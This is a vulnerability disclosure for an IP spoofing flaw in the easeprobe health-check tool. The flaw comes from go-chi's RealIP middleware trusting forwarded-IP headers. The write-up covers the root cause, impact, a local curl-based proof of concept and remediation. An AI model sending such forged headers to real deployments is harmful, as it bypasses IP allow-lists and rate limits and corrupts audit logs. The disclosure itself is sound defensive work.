# IP Spoofing Vulnerability in `easeprobe`

An IP spoofing vulnerability exists in the `easeprobe` project version `2.3.0` and earlier.


[`easeprobe`](https://github.com/megaease/easeprobe) : A simple, standalone, and lightweight tool that can do health/status checking, written in Go.

The code in line `182` of the `web/server.go` file in this project uses the `middleware.RealIP` middleware from `go-chi/chi/v5`.

The `realIP()` function in `go-chi/chi/v5@v5.2.1/middleware/realip.go` directly extracts the client IP from HTTP headers (`X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`) without validating whether the request originates from a trusted reverse proxy. Since there is no trusted proxy CIDR check, any client can send these headers to arbitrarily spoof their IP address.

The `RemoteAddr` field of the incoming HTTP request is overwritten with the attacker-controlled value from these headers. This allows malicious clients to bypass IP-based access controls, evade rate limiting, and pollute audit logs with forged IP addresses.

**I demonstrated this vulnerability by sending crafted HTTP headers in a local test environment, which resulted in successful IP spoofing and access log contamination.**

I put `poc.sh` and `local_config.yaml` files for the malicious reproduction in this directory as well.

[`middleware.RealIP` usage location in the project](https://github.com/megaease/easeprobe/blob/main/web/server.go#L182)

---

## Vulnerability Details

### Affected Versions

- `easeprobe` <= `v2.3.0`
- `github.com/go-chi/chi/v5/middleware` < `v5.3.0` (dependency)

### Root Cause

In `web/server.go`:

```go
r.Use(middleware.RealIP)  // Line 182
r.Use(middleware.Logger)
```

The `middleware.RealIP` from `chi/v5@v5.2.1` implements the following logic in `middleware/realip.go`:

```go
func realIP(r *http.Request) string {
    var ip string

    if tcip := r.Header.Get(trueClientIP); tcip != "" {
        ip = tcip          // controlled by attacker
    } else if xrip := r.Header.Get(xRealIP); xrip != "" {
        ip = xrip          // controlled by attacker
    } else if xff := r.Header.Get(xForwardedFor); xff != "" {
        ip, _, _ = strings.Cut(xff, ",")  // controlled by attacker
    }
    if ip == "" || net.ParseIP(ip) == nil {
        return ""
    }
    return ip
}
```

`net.ParseIP(ip) == nil` only validates the IP format, not the request source. Any client can directly send these headers to spoof their IP.

### Impact

- **IP-based access control bypass**: Attackers can forge `127.0.0.1` or internal network IPs to bypass whitelist restrictions
- **Rate limiting bypass**: Attackers can rotate spoofed IPs to avoid rate limits
- **Audit log pollution**: Server logs record attacker-controlled fake IPs instead of real ones
- **Geo-restriction bypass**: Attackers can forge IPs from allowed regions

---

## Proof of Concept

### Environment

- macOS / Linux
- `easeprobe` v2.3.0 binary

### Steps

1. Create configuration file `local_config.yaml`:

```yaml
http:
  - name: dummy
    url: http://127.0.0.1:12345
    interval: 1h

notify:
  log:
    - name: console
      file: "-"

settings:
  http:
    ip: 0.0.0.0
    port: 8181
    log:
      file: "-"
      self_rotate: false
```

2. Start easeprobe in dry mode:

```bash
./easeprobe -d -f local_config.yaml
```

3. Send normal request (control group):

```bash
curl http://localhost:8181/
```

Access log shows real client IP:
```
"GET http://localhost:8181/ HTTP/1.1" from 192.168.x.x:xxxxx - 200 ...
```

4. Send request with forged `X-Forwarded-For` header:

```bash
curl -H "X-Forwarded-For: 127.0.0.1" http://localhost:8181/
```

Access log shows forged IP:
```
"GET http://localhost:8181/ HTTP/1.1" from 127.0.0.1 - 200 ...
```

5. Additional forged headers also work:

```bash
curl -H "X-Real-IP: 10.0.0.1" http://localhost:8181/
curl -H "True-Client-IP: 192.168.1.100" http://localhost:8181/
```

---

## Remediation

Upgrade `github.com/go-chi/chi/v5` to `v5.3.0` or later, which introduces `TrustedProxyCIDRs` validation:

```go
r.Use(middleware.RealIP)
```

In `v5.3.0+`, the middleware validates the request source against trusted proxy CIDRs before trusting forwarded IP headers.

Alternatively, if no reverse proxy is deployed in front of easeprobe, remove the `middleware.RealIP` usage:

```go
// r.Use(middleware.RealIP)  // Remove this line
```

---

## References

- [GitHub Advisory: GHSA-rjr7-jggh-pgcp](https://github.com/advisories/GHSA-rjr7-jggh-pgcp)
- [chi middleware RealIP source (v5.2.1)](https://github.com/go-chi/chi/blob/v5.2.1/middleware/realip.go)
- [easeprobe web/server.go](https://github.com/megaease/easeprobe/blob/main/web/server.go)
